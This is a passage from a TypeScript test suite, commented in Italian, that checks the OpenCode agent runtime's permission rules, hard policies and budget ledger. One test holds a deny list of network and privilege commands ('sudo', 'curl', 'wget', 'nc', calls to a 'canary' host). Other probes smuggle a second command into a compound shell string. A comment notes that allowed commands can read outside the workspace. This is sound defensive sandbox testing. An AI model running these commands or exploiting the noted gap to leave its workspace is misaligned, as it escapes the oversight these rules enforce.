    expect(schema("shell")?.["required"]).toEqual(["command"]);
    expect(props("shell")).toContain("workdir");
    expect(schema("webfetch")?.["required"]).toEqual(["url"]);
    for (const n of ["read", "write", "edit", "glob", "grep", "shell"]) expect(props(n), n).not.toContain("filePath");

    // forme degli eventi degli strumenti usate dal Translator
    const started = evs.filter((e) => e["type"] === "session.tool.input.started").map((e) => e["data"]);
    expect(started).toHaveLength(TOOL_CASES.length);
    started.forEach((d, i) => expect(d["name"]).toBe(TOOL_CASES[i]!.name));
    const calledById = new Map(evs.filter((e) => e["type"] === "session.tool.called").map((e) => [e["data"]["id"], e["data"]]));

    const rows = [];
    const mismatches: string[] = [];
    for (const [i, c] of TOOL_CASES.entries()) {
      const id = String(started[i]!["id"]);
      const asks: Req[] = evs
        .filter((e) => e["type"] === "permission.asked" && e["data"]["source"]?.["id"] === id)
        .flatMap((e) => (e["data"]["resources"] as string[]).map((resource) => ({ action: String(e["data"]["action"]), resource })));
      const end = evs.find((e) => /^session\.tool\.(success|failed)$/.test(String(e["type"])) && e["data"]["id"] === id);
      const status = end ? String(end["type"]).slice("session.tool.".length) : "missing";
      const error = end?.["data"]["error"] ? `${end["data"]["error"]["type"]}: ${String(end["data"]["error"]["message"]).split("\n")[0]}` : null;
      const ours = permissionRequests(c.name, c.input);
      const serverCovered = asks.some((r) => localEffect(BASE_PERMISSIONS, HARD_POLICIES, r) === "deny");
      const oursCovered = isCoveredCall(c.name, c.input);
      rows.push({ tool: c.name, input: c.input, server: asks, ours, status, error, serverCovered, oursCovered, overApprox: c.overApprox ?? false });

      const label = `${c.name} ${JSON.stringify(c.input)}`;
      if (c.invalid) {
        if (asks.length !== 0 || status !== "failed" || !String(error).includes("Invalid arguments") || oursCovered) {
          mismatches.push(`${label}: atteso fallimento di validazione senza permessi e non coperto`);
        }
        continue;
      }
      expect(calledById.get(id)?.["input"], label).toEqual(c.input);
      const shellOf = (rs: Req[]) => rs.filter((r) => r.action === "shell").map((r) => r.resource).sort();
      const otherOf = (rs: Req[]) => rs.filter((r) => r.action !== "shell" && r.action !== "external_directory").map((r) => `${r.action} ${r.resource}`).sort();
      const extOf = (rs: Req[]) => rs.some((r) => r.action === "external_directory");
      if (JSON.stringify(shellOf(asks)) !== JSON.stringify(shellOf(ours))) mismatches.push(`${label}: shell ${JSON.stringify(shellOf(asks))} ≠ ${JSON.stringify(shellOf(ours))}`);
      if (JSON.stringify(otherOf(asks)) !== JSON.stringify(otherOf(ours))) mismatches.push(`${label}: ${JSON.stringify(otherOf(asks))} ≠ ${JSON.stringify(otherOf(ours))}`);
      const extExpected = c.overApprox ? [false, true] : [extOf(asks), extOf(asks)];
      if (extOf(asks) !== extExpected[0] || extOf(ours) !== extExpected[1]) mismatches.push(`${label}: external_directory server=${extOf(asks)} locale=${extOf(ours)}`);
      // un argomento esterno: il modello locale puo' coprire di piu', mai di meno
      const covExpected = c.overApprox ? oursCovered || !serverCovered : oursCovered === serverCovered;
      if (!covExpected) mismatches.push(`${label}: copertura server=${serverCovered} locale=${oursCovered}`);
    }
    facts["toolPermissionRequests"] = rows;
    facts["toolPermissionMismatches"] = mismatches;
    // 2.4.2 non valuta `external_directory` sugli argomenti: un comando consentito
    // (`git diff *`) legge fuori dal workspace. Il modello locale lo conta coperto.
    facts["externalArgsNotCheckedBy242"] = rows.filter((r) => r.overApprox && !r.serverCovered);
    expect(mismatches).toEqual([]);
  });

  // ------------------------------------------------------------ policy (R12)

  test("r12_hard_policies_deny_intended_commands", { timeout: 120_000 }, async () => {
    // regole tutte allow: solo le policy di HARD_POLICIES possono negare
    const allowAll = [rule("*", "*", "allow")];
    const config = buildConfig({ id: AGENT, model: MODELS.haiku, system: SYSTEM_MARKER, steps: 1 }) as Json;
    config["permissions"] = allowAll;
    config["agents"][AGENT]["permissions"] = allowAll;
    const pws = await prepareWorkspace({ sourceRepo: join(root, "..", ".."), commit: "HEAD" });
    let prt: RuntimeContainer | undefined;
    try {
      prt = await startRuntimeContainer(exec, { ws: pws, config, apiKey: "", version });
      await waitAgents(prt, [AGENT]);
      const s = await api(prt, "POST", "/api/session", { title: "r12", agent: AGENT, location: { directory: "/workspace" } });
      const sid = String(s.body!["data"]["id"]);
      const mustDeny: [string, string][] = [
        ...["sudo", "curl", "wget", "nc"].flatMap((cmd): [string, string][] => [["shell", `${cmd} x`], ["shell", cmd]]),
        ["shell", "curl http://canary:8080/x"],
        ["shell", "nc canary 8080"],
        ...EXEC_TOOL_ACTIONS.flatMap((a): [string, string][] => [[a, "*"], [a, "t3-direct"]]),
      ];
      const mustAllow: [string, string][] = [["shell", "git status"], ["shell", "ls"], ["shell", "curlx"], ["shell", "ncat x"], ["read", "README.md"]];
      const informational: [string, string][] = [["shell", "git status && curl x"], ["shell", "git status; curl x"], ["shell", "CURL x"]];
      const rows: { action: string; resource: string; effect: string }[] = [];
      for (const [action, resource] of [...mustDeny, ...mustAllow, ...informational]) {
        rows.push({ action, resource, effect: await evaluate(prt, sid, AGENT, action, resource) });
      }
      facts["r12"] = {
        policies: HARD_POLICIES,
        rows,
        note:
          "`tool.use` confronta `<azione>:<risorsa>` con la risorsa della policy, stessa semantica delle regole (` *` finale " +
          "copre anche il comando nudo). Sui composti la policy vede la stringa intera, come le regole.",
      };
      const effect = (a: string, r: string) => rows.find((x) => x.action === a && x.resource === r)!.effect;
      expect(mustDeny.filter(([a, r]) => effect(a, r) !== "deny")).toEqual([]);
      expect(mustAllow.filter(([a, r]) => effect(a, r) !== "allow")).toEqual([]);
    } finally {
      await prt?.stop();
      await pws.dispose();
    }
  });

  // ------------------------------------------------------------ prove dirette di T3 (Task 9)

  test("run_direct_probes_with_empty_api_key", { timeout: 180_000 }, async () => {
    const tmp = mkdtempSync(join(tmpdir(), "rt-exp-contract-direct-"));
    const ledger = openLedger(join(tmp, "ledger.json"), 1);
    const runtimes = () => execFileSync("docker", ["ps", "-a", "--filter", "name=rt-exp-run-", "--format", "{{.Names}}"], { encoding: "utf8" }).trim().split("\n").sort();
    const before = runtimes();
    // stesso cablaggio della CLI (realDocker): sidecar, adattatore con probeAgentId
    const docker = await realDocker({ ledger, apiKey: "", campaignId: "contract-direct", resultsDir: tmp });
    try {
      const rows: DirectRow[] = await runDirectProbes({ ...docker.deps, version, campaignId: "contract-direct" });
      expect(rows).toHaveLength(DIRECT_PROBES.length);
      expect(JSON.parse(readFileSync(directPath(tmp, "contract-direct"), "utf8"))).toEqual(rows);
      facts["directProbesEmptyKey"] = rows;
      expect(rows.filter((r) => r.expect === "denied" && r.result !== "denied")).toEqual([]);
      expect(ledger.entries()).toEqual([]);
    } finally {
      await docker.close();
      ledger.close();
      rmSync(tmp, { recursive: true, force: true });
    }
    expect(runtimes()).toEqual(before);
  });
});

// ------------------------------------------------------------ modello vero (solo con la chiave)

// Sulla versione fissata il test c'e' sempre: senza chiave e' saltato e il contratto
// non risulta superato (soglia 7). Su un'altra versione in modalita' keyless
// (scripts/contract-latest.sh) non fa parte del contratto: R37 ripete solo i test senza chiave.
const withModelTest = !(keyless && version !== pinnedVersion);
if (withModelTest) describe.skipIf(reason !== null)("API di OpenCode (contratto, modello vero)", () => {
  // Un solo prompt Haiku minimo, prenotato sul registro con tetto 0,05 USD.
  test("haiku_minimal_prompt_through_ledger", { timeout: 240_000 }, async (ctx) => {
    if (keyless) ctx.skip("modalita' keyless (CONTRACT_KEYLESS=1): nessun prompt al modello vero");
    if (apiKey === "") ctx.skip("ANTHROPIC_API_KEY assente (R37): il prompt Haiku reale non e' stato eseguito");
    const CAP_USD = 0.05;
    const ledger = openLedger(join(root, ".ledger.json"), TOTAL_BUDGET_USD);
    let kws: Workspace | undefined;
    let krt: RuntimeContainer | undefined;
    let cost: number | undefined;
    let adapter: ReturnType<typeof createOpenCodeAdapter> | undefined;
    try {
      const reservation = ledger.reserve(`contract/${version}/${new Date().toISOString()}`, CAP_USD);
      try {
        kws = await prepareWorkspace({ sourceRepo: join(root, "..", ".."), commit: "HEAD" });
        // steps 2, non 1: all'ultimo passo OpenCode accoda "MAXIMUM STEPS REACHED" come messaggio
        // assistant (prefill), che i modelli 5.5 rifiutano con un 400 (API-NOTES §16)
        krt = await startRuntimeContainer(exec, { ws: kws, config: buildConfig(agent(MODELS.haiku, 2)), apiKey, version });
        const a = createOpenCodeAdapter(krt, version, { probeAgentId: AGENT_ID });
        adapter = a;
        await a.ready(AGENT_ID);
        const s = await a.startTask({ agentId: AGENT_ID, model: MODELS.haiku, prompt: "Rispondi solo con la parola: ok" });
        const events: RuntimeEvent[] = [];
        let spent = 0;
        let interrupted = false;
        await a.followEvents(
          s,
          (e) => {
            events.push(e);
            if (e.kind !== "usage") return;
            spent += e.costUsd;
            if (spent > CAP_USD && !interrupted) {
              interrupted = true;
              void a.interrupt(s);
            }
          },
          AbortSignal.timeout(180_000),
        );
        const c = await a.collect(s);
        // M3: mai sotto la stima dal listino (il listino di OpenCode potrebbe sottostimare)
        cost = ledgerCostUsd(MODELS.haiku, c.finalCostUsd, {
          inputTokens: c.inputTokens,
          outputTokens: c.outputTokens,
          cacheReadTokens: c.cacheReadTokens ?? 0,
          cacheWriteTokens: c.cacheWriteTokens ?? 0,
        });
        facts["haiku"] = { events, finalText: c.finalText, finalCostUsd: c.finalCostUsd, inputTokens: c.inputTokens, outputTokens: c.outputTokens };
        expect(events.at(-1)).toEqual({ kind: "done", status: "succeeded" });
        expect(c.finalText.trim()).not.toBe("");
        expect(c.inputTokens).toBeGreaterThan(0);
        expect(c.finalCostUsd).toBeGreaterThan(0);
        expect(c.finalCostUsd).toBeLessThanOrEqual(CAP_USD);
        expect(c.finalCostUsd).toBeCloseTo(spent, 9);
      } finally {
        // costo noto: si chiude la prenotazione; altrimenti resta contata al tetto
        if (cost !== undefined) reservation.settle(cost);
      }
    } finally {
      await adapter?.dispose();
      await krt?.stop();
      await kws?.dispose();
      ledger.close();
    }
  });
});
